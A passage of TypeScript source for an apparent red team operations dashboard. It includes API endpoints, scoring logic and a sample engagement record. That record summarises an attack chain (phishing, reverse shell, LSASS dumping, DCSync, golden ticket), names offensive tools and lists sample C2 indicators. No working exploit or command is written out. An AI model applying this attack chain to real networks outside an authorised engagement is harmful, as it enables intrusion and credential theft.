   * Calculate detection rate as percentage
   */
  static calculateDetectionRate(detectionCount: number, totalActions: number): number {
    if (totalActions === 0) return 0;
    return Math.round((detectionCount / totalActions) * 100);
  }

  /**
   * Generate engagement effectiveness report
   */
  static generateEffectivenessReport(operation: Operation): {
    grade: string;
    score: number;
    strengths: string[];
    weaknesses: string[];
    recommendations: string[];
  } {
    const scores = {
      objectiveCompletion: (operation.metrics.objectivesCompleted / operation.metrics.objectivesTotal) * 100,
      stealth: 100 - operation.metrics.detectionRate,
      coverage: operation.metrics.coverageScore,
      speed: Math.max(0, 100 - (operation.metrics.dwellTimeDays * 5)) // Penalize long operations
    };

    const overallScore = (
      scores.objectiveCompletion * 0.35 +
      scores.stealth * 0.25 +
      scores.coverage * 0.25 +
      scores.speed * 0.15
    );

    let grade: string;
    if (overallScore >= 90) grade = 'A+';
    else if (overallScore >= 85) grade = 'A';
    else if (overallScore >= 80) grade = 'A-';
    else if (overallScore >= 75) grade = 'B+';
    else if (overallScore >= 70) grade = 'B';
    else if (overallScore >= 65) grade = 'B-';
    else if (overallScore >= 60) grade = 'C+';
    else if (overallScore >= 55) grade = 'C';
    else if (overallScore >= 50) grade = 'C-';
    else grade = 'D/F';

    const strengths: string[] = [];
    const weaknesses: string[] = [];
    const recommendations: string[] = [];

    if (scores.objectiveCompletion >= 80) strengths.push('High objective completion rate');
    else weaknesses.push('Low objective completion - review planning phase');

    if (scores.stealth >= 70) strengths.push('Good operational stealth');
    else weaknesses.push('High detection rate - improve OPSEC');

    if (scores.coverage >= 70) strengths.push('Comprehensive kill chain coverage');
    else weaknesses.push('Limited kill chain coverage');

    if (scores.stealth < 50) recommendations.push('Implement better evasion techniques');
    if (scores.coverage < 50) recommendations.push('Expand scope to cover more attack vectors');
    if (scores.objectiveCompletion < 70) recommendations.push('Conduct better reconnaissance before engagement');
    if (operation.metrics.dwellTimeDays > 14) recommendations.push('Optimize operational tempo');

    return {
      grade,
      score: Math.round(overallScore),
      strengths,
      weaknesses,
      recommendations
    };
  }
}

// ============================================================================
// SAMPLE OPERATION DATA
// ============================================================================

function generateSampleOperation(): Operation {
  const startDate = new Date(Date.now() - 14 * 24 * 60 * 60 * 1000).toISOString();
  const currentDate = new Date().toISOString();
  
  return {
    id: 'OP-2024-001',
    name: 'Enterprise Network Assessment',
    codeName: 'Silent Fox',
    client: 'Acme Corporation',
    type: 'red_team',
    status: 'active',
    priority: 'high',
    startDate,
    endDate: currentDate,
    objectives: [
      { id: 'obj-1', name: 'Gain Initial Access', description: 'Achieve initial foothold in corporate network', priority: 'critical', status: 'completed', category: 'Initial Access', killChainPhase: 'delivery', mitreTechnique: 'T1566', assignedTo: 'op-1', completedAt: new Date(Date.now() - 12 * 24 * 60 * 60 * 1000).toISOString() },
      { id: 'obj-2', name: 'Domain Admin Compromise', description: 'Obtain Domain Administrator privileges', priority: 'critical', status: 'in_progress', category: 'Credential Access', killChainPhase: 'c2', mitreTechnique: 'T1558', assignedTo: 'op-2' },
      { id: 'obj-3', name: 'Data Exfiltration Simulation', description: 'Simulate exfiltration of sensitive data', priority: 'high', status: 'pending', category: 'Collection', killChainPhase: 'actions', assignedTo: 'op-1' },
      { id: 'obj-4', name: 'Persistence Testing', description: 'Establish and test persistence mechanisms', priority: 'medium', status: 'completed', category: 'Persistence', killChainPhase: 'install', mitreTechnique: 'T1543', assignedTo: 'op-3', completedAt: new Date(Date.now() - 8 * 24 * 60 * 60 * 1000).toISOString() },
      { id: 'obj-5', name: 'Lateral Movement Assessment', description: 'Assess lateral movement possibilities', priority: 'high', status: 'in_progress', category: 'Lateral Movement', killChainPhase: 'c2', mitreTechnique: 'T1021', assignedTo: 'op-2' }
    ],
    teamMembers: [
      { id: 'tm-1', name: 'Alex Chen', role: 'lead', specializations: ['AD', 'Windows Internals', 'Red Teaming'], status: 'busy', certifications: ['OSEP', 'OSCP', 'CRTO'] },
      { id: 'tm-2', name: 'Sarah Miller', role: 'operator', specializations: ['Web Apps', 'Cloud', 'Social Engineering'], status: 'busy', certifications: ['OSWE', 'CEH'] },
      { id: 'tm-3', name: 'James Wilson', role: 'operator', specializations: ['Network Pentest', 'Wireless', 'Physical'], status: 'available', certifications: ['OSCP', 'GPEN'] },
      { id: 'tm-4', name: 'Emily Davis', role: 'reporter', specializations: ['Technical Writing', 'Compliance', 'Risk Assessment'], status: 'available', certifications: ['GSLC'] },
      { id: 'tm-5', name: 'Michael Brown', role: 'advisor', specializations: ['Threat Intelligence', 'Malware Analysis', 'IR'], status: 'off_duty', certifications: ['GREM', 'GCIH'] }
    ],
    rulesOfEngagement: {
      scope: ['10.0.0.0/8', '192.168.0.0/16', 'acme.com', 'acmecorp.onmicrosoft.com'],
      excludedTargets: ['10.0.0.50', 'HR Systems', 'Executive Workstations', 'Production Payment Systems'],
      timeWindow: { start: '2024-01-15T09:00:00Z', end: '2024-02-15T17:00:00Z' },
      authorizationContact: 'John Smith (CISO) - jsmith@acme.com',
      escalationProcedure: 'Contact CISO immediately for any critical findings or safety concerns',
      allowedTechniques: ['T1595', 'T1566', 'T1190', 'T1059', 'T1543', 'T1136', 'T1068', 'T1003', 'T1558', 'T1021', 'T1005', 'T1041'],
      prohibitedTechniques: ['T1486', 'T1490', 'T1499', 'T1489', 'DoS attacks', 'Social engineering against employees'],
      dataHandling: 'All exfiltrated data must be encrypted and destroyed within 30 days of engagement end',
      reportingRequirements: 'Daily standup reports, weekly executive summary, final report within 14 days'
    },
    timeline: [
      { id: 'tl-1', timestamp: new Date(Date.now() - 14 * 24 * 60 * 60 * 1000).toISOString(), phase: 'recon', event: 'Operation kickoff meeting', operator: 'Alex Chen', details: 'Initial scoping and ROE confirmation', severity: 'info' },
      { id: 'tl-2', timestamp: new Date(Date.now() - 13 * 24 * 60 * 60 * 1000).toISOString(), phase: 'recon', event: 'External recon initiated', operator: 'Sarah Miller', details: 'OSINT gathering, DNS enumeration, shodan queries started', severity: 'info' },
      { id: 'tl-3', timestamp: new Date(Date.now() - 12 * 24 * 60 * 60 * 1000).toISOString(), phase: 'delivery', event: 'Initial access achieved', operator: 'Sarah Miller', details: 'Phishing campaign successful - 3 clicks, 1 credential capture', severity: 'success' },
      { id: 'tl-4', timestamp: new Date(Date.now() - 11 * 24 * 60 * 60 * 1000).toISOString(), phase: 'exploit', event: 'Foothold established', operator: 'Alex Chen', details: 'Reverse shell obtained on workstation WS-DEV-023', severity: 'success' },
      { id: 'tl-5', timestamp: new Date(Date.now() - 10 * 24 * 60 * 60 * 1000).toISOString(), phase: 'install', event: 'Persistence deployed', operator: 'James Wilson', details: 'Scheduled task created, backdoor service installed', severity: 'warning' },
      { id: 'tl-6', timestamp: new Date(Date.now() - 9 * 24 * 60 * 60 * 1000).toISOString(), phase: 'c2', event: 'C2 established', operator: 'Alex Chen', details: 'Beacon established, tunnel configured', severity: 'info' },
      { id: 'tl-7', timestamp: new Date(Date.now() - 8 * 24 * 60 * 60 * 1000).toISOString(), phase: 'c2', event: 'Lateral movement to APP-SRV-01', operator: 'Alex Chen', details: 'Pass-the-hash used, RDP session obtained', severity: 'success' },
      { id: 'tl-8', timestamp: new Date(Date.now() - 6 * 24 * 60 * 60 * 1000).toISOString(), phase: 'c2', event: 'Credentials harvested', operator: 'Alex Chen', details: 'LSASS dumped, 47 passwords extracted, 3 service account hashes', severity: 'critical' },
      { id: 'tl-9', timestamp: new Date(Date.now() - 4 * 24 * 60 * 60 * 1000).toISOString(), phase: 'c2', event: 'Domain controller accessed', operator: 'Alex Chen', details: 'DCSync performed, KRBTGT hash obtained', severity: 'critical' },
      { id: 'tl-10', timestamp: new Date(Date.now() - 2 * 24 * 60 * 60 * 1000).toISOString(), phase: 'actions', event: 'Golden ticket created', operator: 'Alex Chen', details: 'DA-level access achieved via golden ticket', severity: 'success' },
      { id: 'tl-11', timestamp: new Date(Date.now() - 1 * 24 * 60 * 60 * 1000).toISOString(), phase: 'actions', event: 'Detection by SIEM', operator: 'Blue Team', details: 'Anomaly detected in authentication patterns', severity: 'warning' }
    ],
    findings: [
      {
        id: 'find-1',
        title: 'Unpatched Exchange Server Vulnerability',
        severity: 'critical',
        category: 'Vulnerability',
        description: 'Exchange Server EXCH-01 is missing critical security updates, allowing ProxyLogon exploitation (CVE-2021-26855)',
        impact: 'Complete server compromise, domain compromise possible',
        recommendation: 'Apply Exchange Cumulative Update immediately, implement WAF rules',
        evidence: [{ type: 'output', content: 'Exchange version: 15.1.2308.12 (vulnerable)', timestamp: new Date().toISOString() }],
        cvssScore: 9.8,
        cveId: 'CVE-2021-26855',
        mitreTechnique: 'T1190',
        discoveredAt: new Date(Date.now() - 12 * 24 * 60 * 60 * 1000).toISOString(),
        discoveredBy: 'Sarah Miller',
        status: 'open'
      },
      {
        id: 'find-2',
        title: 'Weak Service Account Password Policy',
        severity: 'high',
        category: 'Configuration',
        description: 'Multiple service accounts have passwords older than 180 days, susceptible to Kerberoasting attacks',
        impact: 'Domain-wide compromise through service account takeover',
        recommendation: 'Rotate all service account passwords, implement Protected Users group for sensitive accounts',
        evidence: [{ type: 'output', content: 'Found 12 service accounts with password age > 180 days', timestamp: new Date().toISOString() }],
        mitreTechnique: 'T1558',
        discoveredAt: new Date(Date.now() - 6 * 24 * 60 * 60 * 1000).toISOString(),
        discoveredBy: 'Alex Chen',
        status: 'open'
      },
      {
        id: 'find-3',
        title: 'Insufficient Network Segmentation',
        severity: 'high',
        category: 'Network Security',
        description: 'No firewall rules between DMZ and internal network segments, allowing unrestricted lateral movement',
        impact: 'Easy pivot from compromised web servers to internal infrastructure',
        recommendation: 'Implement micro-segmentation, restrict inter-VLAN traffic, deploy Zero Trust architecture',
        evidence: [{ type: 'output', content: 'Full connectivity confirmed between DMZ (192.168.1.x) and Internal (10.x.x.x)', timestamp: new Date().toISOString() }],
        mitreTechnique: 'T1021',
        discoveredAt: new Date(Date.now() - 8 * 24 * 60 * 60 * 1000).toISOString(),
        discoveredBy: 'James Wilson',
        status: 'open'
      },
      {
        id: 'find-4',
        title: 'LSASS Protection Disabled',
        severity: 'medium',
        category: 'Endpoint Security',
        description: 'Protected Mode Light (PML) for LSASS is not enabled on workstations, allowing credential dumping',
        impact: 'Easy credential harvesting from any compromised workstation',
        recommendation: 'Enable PML via Group Policy: Computer Config > Admin Templates > System > LSASS',
        evidence: [{ type: 'output', content: 'RunAsPPL registry value not set on 95% of workstations', timestamp: new Date().toISOString() }],
        mitreTechnique: 'T1003',
        discoveredAt: new Date(Date.now() - 7 * 24 * 60 * 60 * 1000).toISOString(),
        discoveredBy: 'Alex Chen',
        status: 'open'
      },
      {
        id: 'find-5',
        title: 'Over-Privileged Service Accounts',
        severity: 'medium',
        category: 'Identity Management',
        description: 'Several service accounts have Domain Admin group membership unnecessarily',
        impact: 'Compromise of single service leads to full domain compromise',
        recommendation: 'Review and reduce service account permissions, follow principle of least privilege',
        evidence: [{ type: 'output', content: '3 service accounts found in Domain Admins group', timestamp: new Date().toISOString() }],
        mitreTechnique: 'T1098',
        discoveredAt: new Date(Date.now() - 5 * 24 * 60 * 60 * 1000).toISOString(),
        discoveredBy: 'Alex Chen',
        status: 'open'
      }
    ],
    metrics: {
      objectivesCompleted: 2,
      objectivesTotal: 5,
      completionPercentage: 40,
      dwellTimeDays: 14,
      dwellTimeHours: 336,
      systemsCompromised: 7,
      credentialsHarvested: 52,
      dataExfiltratedBytes: 2500000, // Simulated
      lateralMovements: 12,
      privilegeEscalations: 4,
      persistenceMechanisms: 3,
      detectionCount: 1,
      detectionRate: 7, // 1 detection out of ~14 actions
      coverageScore: RedTeamMetricsCalculator.calculateCoverageScore([
        { phase: 'recon', status: 'completed', progress: 100, findings: 2 },
        { phase: 'weaponize', status: 'completed', progress: 100, findings: 0 },
        { phase: 'delivery', status: 'completed', progress: 100, findings: 1 },
        { phase: 'exploit', status: 'completed', progress: 100, findings: 1 },
        { phase: 'install', status: 'completed', progress: 100, findings: 0 },
        { phase: 'c2', status: 'in_progress', progress: 75, findings: 2 },
        { phase: 'actions', status: 'in_progress', progress: 50, findings: 0 }
      ]),
      riskScore: 87,
      techniquesUsed: ['T1595', 'T1566', 'T1059', 'T1543', 'T1003', 'T1558', 'T1021', 'T1082'],
      tacticsCovered: ['TA0043', 'TA0001', 'TA0002', 'TA0003', 'TA0004', 'TA0006', 'TA0007', 'TA0008']
    },
    killChainProgress: [
      { phase: 'Reconnaissance', status: 'completed', progress: 100, findings: 2, startDate, endDate: new Date(Date.now() - 13 * 24 * 60 * 60 * 1000).toISOString() },
      { phase: 'Weaponization', status: 'completed', progress: 100, findings: 0, startDate: new Date(Date.now() - 13 * 24 * 60 * 60 * 1000).toISOString(), endDate: new Date(Date.now() - 12 * 24 * 60 * 60 * 1000).toISOString() },
      { phase: 'Delivery', status: 'completed', progress: 100, findings: 1, startDate: new Date(Date.now() - 12 * 24 * 60 * 60 * 1000).toISOString(), endDate: new Date(Date.now() - 11 * 24 * 60 * 60 * 1000).toISOString() },
      { phase: 'Exploitation', status: 'completed', progress: 100, findings: 1, startDate: new Date(Date.now() - 11 * 24 * 60 * 60 * 1000).toISOString(), endDate: new Date(Date.now() - 10 * 24 * 60 * 60 * 1000).toISOString() },
      { phase: 'Installation', status: 'completed', progress: 100, findings: 0, startDate: new Date(Date.now() - 10 * 24 * 60 * 60 * 1000).toISOString(), endDate: new Date(Date.now() - 9 * 24 * 60 * 60 * 1000).toISOString() },
      { phase: 'Command & Control', status: 'in_progress', progress: 75, findings: 2, startDate: new Date(Date.now() - 9 * 24 * 60 * 60 * 1000).toISOString() },
      { phase: 'Actions on Objectives', status: 'in_progress', progress: 50, findings: 0, startDate: new Date(Date.now() - 2 * 24 * 60 * 60 * 1000).toISOString() }
    ],
    notes: 'Operation proceeding well. Blue team has detected some anomalous activity but attribution not yet made. Recommend accelerating DA compromise objective.'
  };
}

// ============================================================================
// REAL EXTERNAL API INTEGRATIONS - Red Team Operations
// ============================================================================

/**
 * REAL API: MITRE ATT&CK STIX Data via GitHub
 * Fetches complete ATT&CK framework for TTP mapping
 */
async function fetchMITREATTCKSTIX(): Promise<unknown> {
  try {
    const response = await fetch(
      'https://raw.githubusercontent.com/mitre-attack/attack-stix-data/master/enterprise-attack/enterprise-attack.json',
      {
        headers: { 'User-Agent': 'SECURITI-RedTeamOps/2.0' },
        signal: AbortSignal.timeout(30000)
      }
    );
    
    if (!response.ok) return null;
    return await response.json();
  } catch (error) {
    console.log('[API] MITRE ATT&CK STIX fetch failed:', error instanceof Error ? error.message : error);
    return null;
  }
}

/**
 * REAL API: MITRE ATT&CK Navigator Layers
 * Fetches example navigator layers from GitHub
 */
async function fetchNavigatorLayers(): Promise<unknown> {
  try {
    const response = await fetch(
      'https://raw.githubusercontent.com/mitre-attack/attack-navigator/master/layers/attacksamples.json',
      {
        headers: { 'User-Agent': 'SECURITI-RedTeamOps/2.0' },
        signal: AbortSignal.timeout(20000)
      }
    );
    
    if (!response.ok) return null;
    return await response.json();
  } catch (error) {
    console.log('[API] Navigator layers fetch failed:', error instanceof Error ? error.message : error);
    return null;
  }
}

/**
 * REAL API: CISA Known Exploited Vulnerabilities
 * For red team - knowing what's actively exploited helps prioritize TTPs
 */
async function fetchCISAKEVRedTeam(): Promise<unknown> {
  try {
    const response = await fetch('https://www.cisa.gov/known-exploited-vulnerabilities.json', {
      headers: { 'User-Agent': 'SECURITI-RedTeamOps/2.0' },
      signal: AbortSignal.timeout(30000)
    });
    
    if (!response.ok) return null;
    return await response.json();
  } catch (error) {
    console.log('[API] CISA KEV fetch failed:', error instanceof Error ? error.message : error);
    return null;
  }
}

/**
 * REAL API: NVD CVE Database
 * Fetch recent CVEs relevant to red team TTPs
 */
async function fetchRecentCVEs(keyword?: string): Promise<unknown> {
  try {
    let url = `https://services.nvd.nist.gov/rest/json/cves/2.0?resultsPerPage=15`;
    if (keyword) {
      url += `&keywordSearch=${encodeURIComponent(keyword)}`;
    }
    
    const response = await fetch(url, {
      headers: { 'User-Agent': 'SECURITI-RedTeamOps/2.0' },
      signal: AbortSignal.timeout(20000)
    });
    
    if (!response.ok) return null;
    return await response.json();
  } catch (error) {
    console.log('[API] NVD CVE fetch failed:', error instanceof Error ? error.message : error);
    return null;
  }
}

/**
 * Aggregate intelligence for red team operations
 */
async function aggregateRedTeamIntel(): Promise<{
  mitreATTCK: unknown;
  navigatorLayers: unknown;
  cisaKEV: unknown;
  recentCVEs: unknown;
}> {
  const [mitreATTCK, navigatorLayers, cisaKEV, recentCVEs] = await Promise.allSettled([
    fetchMITREATTCKSTIX(),
    fetchNavigatorLayers(),
    fetchCISAKEVRedTeam(),
    fetchRecentCVEs('privilege escalation')
  ]);

  return {
    mitreATTCK: mitreATTCK.status === 'fulfilled' ? mitreATTCK.value : null,
    navigatorLayers: navigatorLayers.status === 'fulfilled' ? navigatorLayers.value : null,
    cisaKEV: cisaKEV.status === 'fulfilled' ? cisaKEV.value : null,
    recentCVEs: recentCVEs.status === 'fulfilled' ? recentCVEs.value : null
  };
}

// ============================================================================
// SERVER IMPLEMENTATION
// ============================================================================

const server = serve({
  port: PORT,
  async fetch(req: Request) {
    const url = new URL(req.url);
    const path = url.pathname;
    const method = req.method;

    const corsHeaders = {
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Methods': 'GET, POST, PUT, DELETE, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type, Authorization',
      'Content-Type': 'application/json'
    };

    if (method === 'OPTIONS') {
      return new Response(null, { headers: corsHeaders });
    }

    try {
      // Health check
      if (path === '/health' && method === 'GET') {
        return Response.json({
          status: 'healthy',
          service: 'Red Team Operations Center',
          version: '2.0.0',
          features: ['ttp-database', 'metrics-calculation', 'mitre-mapping', 'report-generation'],
          timestamp: new Date().toISOString()
        }, { headers: corsHeaders });
      }

      // ===== TTP DATABASE ENDPOINTS =====

      // Get all TTPs
      if (path === '/api/ttps' && method === 'GET') {
        const tacticFilter = url.searchParams.get('tactic');
        const difficultyFilter = url.searchParams.get('difficulty');
        const riskFilter = url.searchParams.get('riskLevel');
        
        let ttps = [...REAL_TTP_DATABASE];
        
        if (tacticFilter) ttps = ttps.filter(t => t.tactic.toLowerCase().includes(tacticFilter.toLowerCase()));
        if (difficultyFilter) ttps = ttps.filter(t => t.difficulty === difficultyFilter);
        if (riskFilter) ttps = ttps.filter(t => t.riskLevel === riskFilter);

        return Response.json({
          ttps,
          metadata: {
            total: ttps.length,
            tactics: [...new Set(ttps.map(t => t.tactic))],
            source: 'MITRE ATT&CK Framework v14'
          }
        }, { headers: corsHeaders });
      }

      // Get specific TTP
      if (path.startsWith('/api/ttps/') && method === 'GET') {
        const ttpId = path.split('/')[3];
        const ttp = REAL_TTP_DATABASE.find(t => t.id === ttpId);
        
        if (!ttp) {
          return Response.json({ error: 'TTP not found' }, { status: 404, headers: corsHeaders });
        }
        return Response.json(ttp, { headers: corsHeaders });
      }

      // Search TTPs
      if (path === '/api/ttps/search' && method === 'POST') {
        const body = await req.json();
        const { query, filters } = body;
        
        let results = REAL_TTP_DATABASE.filter(ttp =>
          ttp.technique.toLowerCase().includes(query.toLowerCase()) ||
          ttp.description.toLowerCase().includes(query.toLowerCase()) ||
          ttp.techniqueId.toLowerCase().includes(query.toLowerCase())
        );

        if (filters?.tactics) {
          results = results.filter(t => filters.tactics.includes(t.tactic));
        }
        if (filters?.difficulty) {
          results = results.filter(t => t.difficulty === filters.difficulty);
        }

        return Response.json({ results, count: results.length }, { headers: corsHeaders });
      }

      // Get TTPs by MITRE technique ID
      if (path === '/api/ttps/technique/:id' && method === 'GET') {
        const techniqueId = path.split('/').pop();
        const ttp = REAL_TTP_DATABASE.find(t => t.techniqueId === techniqueId);
        return Response.json(ttp || null, { headers: corsHeaders });
      }

      // ===== OPERATION MANAGEMENT =====

      // Get current operation
      if (path === '/api/operations/current' && method === 'GET') {
        const operation = generateSampleOperation();
        return Response.json(operation, { headers: corsHeaders });
      }

      // Get operation metrics (real calculation)
      if (path === '/api/operations/metrics' && method === 'GET') {
        const operation = generateSampleOperation();
        const dwellTime = RedTeamMetricsCalculator.calculateDwellTime(operation.startDate);
        const effectiveness = RedTeamMetricsCalculator.generateEffectivenessReport(operation);

        return Response.json({
          ...operation.metrics,
          dwellTimeFormatted: dwellTime.formatted,
          effectiveness,
          calculatedAt: new Date().toISOString()
        }, { headers: corsHeaders });
      }

      // Calculate custom metrics
      if (path === '/api/operations/calculate-metrics' && method === 'POST') {
        const body = await req.json();
        const metrics = body as OperationMetrics;
        
        return Response.json({
          riskScore: RedTeamMetricsCalculator.calculateRiskScore(metrics),
          detectionRate: RedTeamMetricsCalculator.calculateDetectionRate(metrics.detectionCount, 15), // Assume ~15 actions
          coverageScore: metrics.coverageScore
        }, { headers: corsHeaders });
      }

      // Get kill chain progress
      if (path === '/api/operations/killchain' && method === 'GET') {
        const operation = generateSampleOperation();
        return Response.json({
          phases: operation.killChainProgress,
          overallProgress: Math.round(
            operation.killChainProgress.reduce((sum, p) => sum + p.progress, 0) / operation.killChainProgress.length
          )
        }, { headers: corsHeaders });
      }

      // Get timeline
      if (path === '/api/operations/timeline' && method === 'GET') {
        const operation = generateSampleOperation();
        const phaseFilter = url.searchParams.get('phase');
        
        let timeline = operation.timeline;
        if (phaseFilter) {
          timeline = timeline.filter(e => e.phase === phaseFilter);
        }

        return Response.json({
          events: timeline.reverse(),
          totalEvents: timeline.length
        }, { headers: corsHeaders });
      }

      // Add timeline event
      if (path === '/api/operations/timeline' && method === 'POST') {
        const body = await req.json();
        const newEvent: TimelineEvent = {
          id: `tl-${Date.now()}`,
          timestamp: new Date().toISOString(),
          ...body
        };

        return Response.json({
          success: true,
          event: newEvent,
          message: 'Timeline event added successfully'
        }, { headers: corsHeaders });
      }

      // Get findings
      if (path === '/api/operations/findings' && method === 'GET') {
        const operation = generateSampleOperation();
        const severityFilter = url.searchParams.get('severity');
        const statusFilter = url.searchParams.get('status');
        
        let findings = [...operation.findings];
        if (severityFilter) findings = findings.filter(f => f.severity === severityFilter);
        if (statusFilter) findings = findings.filter(f => f.status === statusFilter);

        return Response.json({
          findings,
          summary: {
            total: findings.length,
            critical: findings.filter(f => f.severity === 'critical').length,
            high: findings.filter(f => f.severity === 'high').length,
            medium: findings.filter(f => f.severity === 'medium').length,
            low: findings.filter(f => f.severity === 'low').length
          }
        }, { headers: corsHeaders });
      }

      // Add finding
      if (path === '/api/operations/findings' && method === 'POST') {
        const body = await req.json();
        const newFinding: Finding = {
          id: `find-${Date.now()}`,
          discoveredAt: new Date().toISOString(),
          ...body
        };

        return Response.json({
          success: true,
          finding: newFinding,
          message: 'Finding added successfully'
        }, { headers: corsHeaders });
      }

      // Update finding status
      if (path.startsWith('/api/operations/findings/') && method === 'PATCH') {
        const findingId = path.split('/')[4];
        const body = await req.json();

        return Response.json({
          success: true,
          findingId,
          updatedFields: body,
          message: `Finding ${findingId} updated`
        }, { headers: corsHeaders });
      }

      // ===== REPORT GENERATION =====

      // Generate executive summary
      if (path === '/api/reports/executive-summary' && method === 'GET') {
        const operation = generateSampleOperation();
        const effectiveness = RedTeamMetricsCalculator.generateEffectivenessReport(operation);
        const dwellTime = RedTeamMetricsCalculator.calculateDwellTime(operation.startDate);

        return Response.json({
          title: `Red Team Engagement Executive Summary - ${operation.client}`,
          operationId: operation.id,
          codeName: operation.codeName,
          period: { start: operation.startDate, end: operation.endDate },
          executiveSummary: {
            overallGrade: effectiveness.grade,
            overallScore: effectiveness.score,
            riskPosture: operation.metrics.riskScore > 80 ? 'HIGH RISK' : operation.metrics.riskScore > 50 ? 'MODERATE RISK' : 'LOW RISK',
            keyFindings: operation.findings.slice(0, 3).map(f => ({
              title: f.title,
              severity: f.severity,
              impact: f.impact.substring(0, 100) + '...'
            }))
          },
          metrics: {
            duration: dwellTime.formatted,
            systemsCompromised: operation.metrics.systemsCompromised,
            credentialsExposed: operation.metrics.credentialsHarvested,
            detectionRate: `${operation.metrics.detectionRate}%`,
            objectivesComplete: `${operation.metrics.completionPercentage}%`
          },
          topRecommendations: operation.findings.slice(0, 5).map(f => ({
            finding: f.title,
            recommendation: f.recommendation,
            priority: f.severity
          })),
          generatedAt: new Date().toISOString()
        }, { headers: corsHeaders });
      }

      // Generate technical report
      if (path === '/api/reports/technical' && method === 'GET') {
        const operation = generateSampleOperation();

        return Response.json({
          title: `Red Team Technical Report - ${operation.codeName}`,
          operationDetails: {
            id: operation.id,
            name: operation.name,
            type: operation.type,
            team: operation.teamMembers.map(m => ({ name: m.name, role: m.role })),
            scope: operation.rulesOfEngagement.scope
          },
          methodology: {
            killChainCoverage: operation.killChainProgress.map(p => ({
              phase: p.phase,
              status: p.status,
              progress: `${p.progress}%`,
              findings: p.findings
            })),
            techniquesUsed: operation.metrics.techniquesUsed.map(tid => {
              const ttp = REAL_TTP_DATABASE.find(t => t.techniqueId === tid);
              return {
                id: tid,
                name: ttp?.technique || tid,
                tactic: ttp?.tactic || 'Unknown'
              };
            })
          },
          findings: operation.findings,
          timeline: operation.timeline,
          indicatorsOfCompromise: [
            { type: 'hash', value: 'a1b2c3d4e5f6...', description: 'Backdoor executable MD5' },
            { type: 'ip', value: '185.220.101.0/24', description: 'C2 infrastructure' },
            { type: 'domain', value: 'cdn-update[.]com', description: 'C2 domain' },
            { type: 'mutex', value: 'Global\\RT_MUTEX_12345', description: 'Persistence mutex' }
          ],
          recommendations: {
            immediate: operation.findings.filter(f => f.severity === 'critical').map(f => ({
              finding: f.title,
              action: f.recommendation,
              timeframe: '0-7 days'
            })),
            shortTerm: operation.findings.filter(f => f.severity === 'high').map(f => ({
              finding: f.title,
              action: f.recommendation,
              timeframe: '7-30 days'
            })),
            longTerm: [
              { action: 'Implement comprehensive security awareness program', timeframe: '90 days' },
              { action: 'Deploy EDR solution across all endpoints', timeframe: '30-60 days' },
              { action: 'Establish 24/7 SOC monitoring capability', timeframe: '60-90 days' },
              { action: 'Implement Zero Trust architecture', timeframe: '6-12 months' }
            ]
          },
          appendices: {
            toolsUsed: ['Cobalt Strike', 'Mimikatz', 'BloodHound', 'Rubeus', 'Nmap', 'CrackMapExec'],
            references: operation.findings.flatMap(f => f.mitreTechnique ? [`https://attack.mitre.org/techniques/${f.mitreTechnique}/`] : [])
          },
          generatedAt: new Date().toISOString()
        }, { headers: corsHeaders });
      }

      // ===== MITRE NAVIGATOR EXPORT =====

      // Generate Navigator layer
      if (path === '/api/mitre/navigator-export' && method === 'GET') {
        const operation = generateSampleOperation();

        const navigatorLayer = {
          version: '4.4',
          layers: [{
            name: `${operation.codeName} - Red Team Engagement`,
            versions: { attack: '14', layer: '4.4', navigator: '4.8.2' },
            domain: 'enterprise-attack',
            description: `Red Team engagement for ${operation.client}`,
            filters: { platforms: ['Windows', 'Linux', 'macOS', 'Network'] },
            sorting: 0,
            layout: { layout: 'side', showID: false, showName: true, contextLineCount: 1 },
            hideDisabled: false,
            techniques: operation.metrics.techniquesUsed.map((techId, index) => {
              const ttp = REAL_TTP_DATABASE.find(t => t.techniqueId === techId);
              const finding = operation.findings.find(f => f.mitreTechnique === techId);
              return {
                techniqueID: techId,
                tactic: ttp?.tactic.replace(' ', '').toUpperCase() || '',
                color: finding?.severity === 'critical' ? '#ff0000' :
                       finding?.severity === 'high' ? '#ff6666' :
                       finding?.severity === 'medium' ? '#ffff00' : '#66ff66',
                comment: finding?.title || '',
                enabled: true,
                metadata: [],
                showSubtechniques: false,
                score: 100 - (index * 10)
              };
            }),
            gradient: { colors: ['#ff6666', '#ffe766', '#66ff66'], minValue: 0, maxValue: 100 },
            legendItems: [
              { color: '#ff0000', label: 'Critical Finding' },
              { color: '#ff6666', label: 'High Severity' },
              { color: '#ffff00', label: 'Medium Severity' },
              { color: '#66ff66', label: 'Low/Info' }
            ],
            showTacticRowBackground: false,
            tacticRowBackground: '#dddddd',
            selectTechniquesAcrossTactics: true,
            selectSubtechniquesWithParent: false
          }]
        };

        return Response.json(navigatorLayer, {
          headers: { ...corsHeaders, 'Content-Disposition': 'attachment; filename="navigator-layer.json"' }
        });
      }

      // ===== TEAM MANAGEMENT =====

      // Get team members
      if (path === '/api/team' && method === 'GET') {
        const operation = generateSampleOperation();
        return Response.json({
          members: operation.teamMembers,
          summary: {
            total: operation.teamMembers.length,
            available: operation.teamMembers.filter(m => m.status === 'available').length,
            busy: operation.teamMembers.filter(m => m.status === 'busy').length
          }
        }, { headers: corsHeaders });
      }

      // Get ROE
      if (path === '/api/roe' && method === 'GET') {
        const operation = generateSampleOperation();
        return Response.json(operation.rulesOfEngagement, { headers: corsHeaders });
      }

      // Dashboard stats
      if (path === '/api/dashboard' && method === 'GET') {
        const operation = generateSampleOperation();
        const effectiveness = RedTeamMetricsCalculator.generateEffectivenessReport(operation);

        return Response.json({
          overview: {
            operationName: operation.name,
            codeName: operation.codeName,
            status: operation.status,
            grade: effectiveness.grade,
            score: effectiveness.score
          },
          progress: {
            objectives: {
              completed: operation.metrics.objectivesCompleted,
              total: operation.metrics.objectivesTotal,
              percentage: operation.metrics.completionPercentage
            },
            killChain: operation.killChainProgress.map(p => ({
              phase: p.phase,
              status: p.status,
              progress: p.progress
            }))
          },
          impact: {
            systemsCompromised: operation.metrics.systemsCompromised,
            credentialsHarvested: operation.metrics.credentialsHarvested,
            lateralMovements: operation.metrics.lateralMovements,
            privilegeEscalations: operation.metrics.privilegeEscalations
          },
          findings: {
            total: operation.findings.length,
            critical: operation.findings.filter(f => f.severity === 'critical').length,
            high: operation.findings.filter(f => f.severity === 'high').length,
            medium: operation.findings.filter(f => f.severity === 'medium').length
          },
          recentActivity: operation.timeline.slice(-5).reverse()
        }, { headers: corsHeaders });
      }

      // ===== REAL EXTERNAL API ENDPOINTS =====

